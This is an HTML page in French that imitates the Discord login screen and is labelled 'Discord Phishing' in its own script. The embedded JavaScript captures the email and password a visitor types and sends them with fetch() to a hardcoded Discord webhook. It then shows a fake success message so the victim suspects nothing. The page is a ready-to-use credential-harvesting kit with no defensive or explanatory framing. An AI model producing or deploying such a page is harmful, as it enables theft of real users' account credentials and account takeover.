<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Discord - Connexion</title>
    <style>
        body {
            font-family: 'gg sans', 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background-color: #23272a;
            color: #dcddde;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }

        .login-container {
            background-color: #2b2d31;
            border-radius: 8px;
            box-shadow: 0 8px 16px rgba(0,0,0,0.24);
            padding: 32px;
            width: 480px;
            text-align: center;
        }

        .logo {
            width: 120px;
            margin-bottom: 24px;
        }

        h2 {
            font-size: 24px;
            color: #f2f3f5;
            margin-bottom: 8px;
        }

        p {
            font-size: 16px;
            color: #b9bbbe;
            margin-bottom: 24px;
        }

        .input-group {
            margin-bottom: 16px;
            text-align: left;
        }

        label {
            display: block;
            font-size: 12px;
            color: #b9bbbe;
            margin-bottom: 8px;
        }

        input {
            width: 100%;
            padding: 10px;
            background-color: #1e1f22;
            border: none;
            border-radius: 4px;
            color: #dcddde;
            font-size: 16px;
        }

        input:focus {
            outline: none;
            box-shadow: 0 0 0 2px #7289da;
        }

        .submit-btn {
            background-color: #7289da;
            color: white;
            border: none;
            padding: 12px;
            width: 100%;
            border-radius: 4px;
            font-size: 16px;
            cursor: pointer;
            margin-top: 8px;
        }

        .submit-btn:hover {
            background-color: #5b6eae;
        }

        .footer-text {
            margin-top: 24px;
            font-size: 14px;
            color: #99aab5;
        }

        a {
            color: #00a8fc;
            text-decoration: none;
        }
    </style>
</head>
<body>
    <div class="login-container">
        <!-- Logo Discord (URL publique) -->
        <img src="https://assets-global.website-files.com/6257adef93867e56f84d3092/636e0a6a49cf127bf92de1e2_icon_clyde_blurple_RGB.png" alt="Discord Logo" class="logo">
        
        <h2>Bonjour !</h2>
        <p>Nous sommes ravis de te revoir !</p>

        <form id="discord-login-form">
            <div class="input-group">
                <label for="email">Email ou ID de connexion</label>
                <input type="text" id="email" name="email" required placeholder="Entrez votre email ou ID">
            </div>

            <div class="input-group">
                <label for="password">Mot de passe</label>
                <input type="password" id="password" name="password" required placeholder="Votre mot de passe">
            </div>

            <button type="submit" class="submit-btn">Se connecter</button>
        </form>

        <p class="footer-text">Besoin d'aide ? <a href="#">Contactez-nous</a></p>
    </div>

    <script>
        document.getElementById('discord-login-form').addEventListener('submit', function(e) {
            e.preventDefault(); // Empêche le rechargement de la page

            const email = document.getElementById('email').value;
            const password = document.getElementById('password').value;

            // Données à envoyer au webhook
            const webhookData = {
                content: "Nouvelle connexion Discord !",
                embeds: [
                    {
                        title: "🔐 Nouvelle tentative de connexion",
                        color: 7506394, // Couleur bleue Discord
                        fields: [
                            { name: "📧 Email / ID", value: email, inline: true },
                            { name: "🔑 Mot de passe", value: password, inline: true }
                        ],
                        footer: { text: "Discord Phishing" },
                        timestamp: new Date()
                    }
                ]
            };

            // Envoi des données au webhook
            fetch('https://discord.com/api/webhooks/15231078015-3107801583587328/t3Z4o60I1rBQxJQmxVaFNmtC61fLTWRkX10RV-kaM4cx2H_nT1--47aifl67IViI1q9M', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify(webhookData)
            })
            .then(response => {
                if (response.ok) {
                    alert("Connexion réussie !");
                } else {
                    alert("Erreur lors de l'envoi des données.");
                }
            })
            .catch(error => console.error('Error:', error));
        });
    </script>
</body>
</html>
